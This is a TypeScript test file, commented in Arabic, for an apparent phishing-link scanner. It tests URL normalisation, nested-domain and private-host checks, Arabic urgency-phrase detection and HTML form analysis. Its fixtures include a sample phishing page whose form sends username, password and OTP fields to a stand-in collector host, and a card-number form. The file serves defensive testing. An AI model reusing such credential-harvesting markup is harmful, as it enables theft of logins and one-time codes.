import { describe, expect, it } from "vitest";
import { extractSharedUrl } from "../src/lib/scan/share";
import { findNestedDomain, isPrivateHost, normalizeInput } from "../src/lib/scan/net";
import { analyzeHtml } from "../src/lib/scan/html";
import { detectPressurePhrases } from "../src/lib/scan/arabic-pressure";

/**
 * اختبارات البنية النقية فقط (بلا شبكة): تطبيع الرابط، استخراج الروابط من
 * نص مشاركة، تحليل HTML، وكشف الصياغة العربية. هذه هي الأجزاء التي تتغير
 * فيها القرارات عند تعديل الأوزان، لذا تثبيتها يحمي نتائج العرض.
 */

describe("normalizeInput", () => {
  it("يفصل النطاق الحقيقي عن النطاق المدسوس في اسم المضيف", () => {
    const input = normalizeInput("https://stc.com.sa.verify-login.xyz/account");

    expect(input.host).toBe("stc.com.sa.verify-login.xyz");
    expect(input.domain).toBe("verify-login.xyz");
    expect(input.normalized).toBe("https://stc.com.sa.verify-login.xyz/account");
  });

  it("يقبل النطاق المجرد ويضيف https", () => {
    const input = normalizeInput("example.com/login");

    expect(input.domain).toBe("example.com");
    expect(input.normalized.startsWith("https://")).toBe(true);
  });

  it("يكشف النطاق المدسوس", () => {
    expect(findNestedDomain("stc.com.sa.verify-login.xyz")).toBeTruthy();
    expect(findNestedDomain("www.stc.com.sa")).toBeNull();
  });

  it("يرفض العناوين الخاصة والمحلية", () => {
    expect(isPrivateHost("127.0.0.1")).toBe(true);
    expect(isPrivateHost("localhost")).toBe(true);
    expect(isPrivateHost("169.254.169.254")).toBe(true);
    expect(isPrivateHost("example.com")).toBe(false);
  });
});

describe("extractSharedUrl", () => {
  it("يستخرج رابطًا مفككًا من نص واتساب", () => {
    expect(extractSharedUrl({ text: "شوف هذا hxxps://evil[.]com/login بسرعة" })).toBe(
      "https://evil.com/login",
    );
  });

  it("يستخرج نطاقًا مجردًا مع مسار", () => {
    expect(extractSharedUrl({ text: "افتح www.example.com/promo" })).toBe(
      "https://www.example.com/promo",
    );
  });

  it("لا يعتبر البريد الإلكتروني رابطًا", () => {
    expect(extractSharedUrl({ text: "راسلنا على support@example.com" })).toBeNull();
  });

  it("لا يعتبر اسم ملف نطاقًا", () => {
    expect(extractSharedUrl({ text: "المرفق: facture.pdf" })).toBeNull();
  });
});

describe("detectPressurePhrases", () => {
  it("يكشف العبارة مع التشكيل والتطويل", () => {
    expect(detectPressurePhrases("تَمَّ تَعْلِيقُ حِسَابِكَ")).toContain(
      "تم تعليق حسابك",
    );
    expect(detectPressurePhrases("حســـابك موقوف")).toContain("حسابك موقوف");
  });

  it("يكشف الاستعجال الزمني", () => {
    expect(
      detectPressurePhrases("سيتم إغلاق حسابك خلال 24 ساعة، أكّد هويتك"),
    ).toContain("سيتم اغلاق حسابك");
  });

  it("لا يرفع الخطر على عبارة مشروعة عامة", () => {
    expect(detectPressurePhrases("أدخل رمز التحقق الذي وصلك في رسالة")).toHaveLength(
      0,
    );
    expect(detectPressurePhrases("")).toHaveLength(0);
  });
});

describe("analyzeHtml", () => {
  const phishing = `<!doctype html><html lang="ar"><head><title>تم تعليق حسابك</title></head>
    <body>
      <form action="https://collector.example/steal" method="post">
        <input type="text" name="user" />
        <input type="password" name="pass" />
        <input type="text" name="otp" />
      </form>
    </body></html>`;

  it("يعدّ حقول كلمة المرور ورمز التحقق", () => {
    const page = analyzeHtml(phishing, "https://evil.example/", "evil.example");

    expect(page.passwordInputs).toBe(1);
    expect(page.otpInputs).toBe(1);
  });

  it("يكشف النموذج الذي يرسل البيانات خارج النطاق", () => {
    const page = analyzeHtml(phishing, "https://evil.example/", "evil.example");

    expect(page.forms).toHaveLength(1);
    expect(page.forms[0]?.actionKind).toBe("cross");
  });

  it("يكشف طلب بيانات البطاقة", () => {
    const page = analyzeHtml(
      `<html><body><form action="/pay"><input name="cc-number" /><input name="cvv" /></form></body></html>`,
      "https://evil.example/",
      "evil.example",
    );

    expect(page.cardInputs).toBe(2);
  });
});
